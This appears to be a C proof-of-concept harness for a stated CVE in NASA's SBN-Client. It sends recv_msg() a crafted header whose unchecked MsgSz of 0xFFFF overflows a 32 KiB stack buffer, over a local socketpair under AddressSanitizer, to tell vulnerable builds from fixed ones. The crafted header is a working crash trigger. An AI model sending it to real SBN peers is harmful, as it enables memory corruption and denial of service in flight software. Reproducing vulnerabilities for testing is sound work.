/*
** CVE-2026-151155 harness: drive NASA SBN-Client recv_msg() with an attacker
** controlled SBN header whose MsgSz field exceeds the stack buffer.
**
** SBN-Client v1.0_cfe_6.7 reads SBN_PACKED_HDR_SZ (7) bytes from the SBN TCP
** peer, unpacks MsgSz (uint16) and then calls
**     CFE_SBN_CLIENT_ReadBytes(sockfd, msg[CFE_SB_MAX_SB_MSG_SIZE], MsgSz)
** without validating MsgSz.  CFE_SB_MAX_SB_MSG_SIZE is 32768 in the cFE 6.7
** sample mission configuration, so MsgSz = 0xFFFF overflows a 32 KiB stack
** object in recv_msg() and in ingest_app_message().
**
** The harness replaces the TCP peer with a socketpair, queues a 7-byte SBN
** header (MsgSz=65535, MsgType=SBN_APP_MSG or SBN_HEARTBEAT_MSG, CpuID=2) and
** 32768 + 1 payload bytes, then calls recv_msg() exactly as the SBN receive
** task does.  The header makes read(2) ask for 65535 bytes; queuing only one
** byte past the 32 KiB stack object lets AddressSanitizer flag the first byte
** of the out-of-bounds write before the remaining overrun could clobber
** unrelated stack state (a 32 KiB overrun makes the abort itself
** non-deterministic).  SO_SNDBUF is raised so the write cannot block.
**
** usage: harness <app|heartbeat>
*/
#include <stdio.h>
#include <string.h>
#include <stdint.h>
#include <unistd.h>
#include <sys/types.h>
#include <sys/socket.h>

#include "sbn_client.h"
#include "sbn_client_defs.h"

#define BUF_SZ   32768          /* CFE_SB_MAX_SB_MSG_SIZE (cFE 6.7 default) */
#define MSG_SZ   0xFFFF         /* attacker-controlled uint16 MsgSz */
#define SURPLUS  1              /* bytes queued past the stack object */

static void put_header(unsigned char *b, uint16_t msg_sz, uint8_t msg_type,
                       uint32_t cpu_id)
{
    b[0] = (unsigned char)(msg_sz >> 8);
    b[1] = (unsigned char)(msg_sz & 0xFF);
    b[2] = msg_type;
    b[3] = (unsigned char)(cpu_id >> 24);
    b[4] = (unsigned char)(cpu_id >> 16);
    b[5] = (unsigned char)(cpu_id >> 8);
    b[6] = (unsigned char)(cpu_id & 0xFF);
}

static int write_all(int fd, const unsigned char *buf, size_t len)
{
    size_t off = 0;

    while (off < len)
    {
        ssize_t n = write(fd, buf + off, len - off);

        if (n <= 0)
        {
            return -1;
        }
        off += (size_t)n;
    }
    return 0;
}

int main(int argc, char **argv)
{
    const char *mode = (argc > 1) ? argv[1] : "app";
    int app_mode;
    int sv[2];
    int sndbuf = 1 << 20;
    unsigned char hdr[SBN_PACKED_HDR_SZ];
    static unsigned char payload[MSG_SZ];
    size_t send_len = BUF_SZ + SURPLUS;
    int32 status;

    if (strcmp(mode, "app") == 0)
    {
        app_mode = 1;
    }
    else if (strcmp(mode, "heartbeat") == 0)
    {
        app_mode = 0;
    }
    else
    {
        fprintf(stderr, "usage: %s <app|heartbeat>\n", argv[0]);
        return 2;
    }

    memset(payload, 'A', sizeof(payload));
    put_header(hdr, MSG_SZ, app_mode ? SBN_APP_MSG : SBN_HEARTBEAT_MSG, 2);

    if (socketpair(AF_UNIX, SOCK_STREAM, 0, sv) != 0)
    {
        perror("socketpair");
        return 2;
    }
    (void)setsockopt(sv[0], SOL_SOCKET, SO_SNDBUF, &sndbuf, sizeof(sndbuf));

    printf("[*] mode=%s MsgType=0x%02X MsgSz=%u stack_buffer=%d payload=%u\n",
           app_mode ? "recv_msg/ingest_app_message" : "recv_msg/heartbeat",
           app_mode ? SBN_APP_MSG : SBN_HEARTBEAT_MSG,
           MSG_SZ, BUF_SZ, (unsigned)send_len);
    fflush(stdout);

    if (write_all(sv[0], hdr, sizeof(hdr)) != 0 ||
        write_all(sv[0], payload, send_len) != 0)
    {
        perror("write");
        return 2;
    }

    /* Vulnerable build: ASan aborts inside CFE_SBN_CLIENT_ReadBytes.
     * Fixed build:   MsgSz is rejected, no payload byte is read. */
    status = recv_msg(sv[1]);

    printf("[+] recv_msg returned 0x%08X\n", (unsigned int)status);
    fflush(stdout);
    return 0;
}
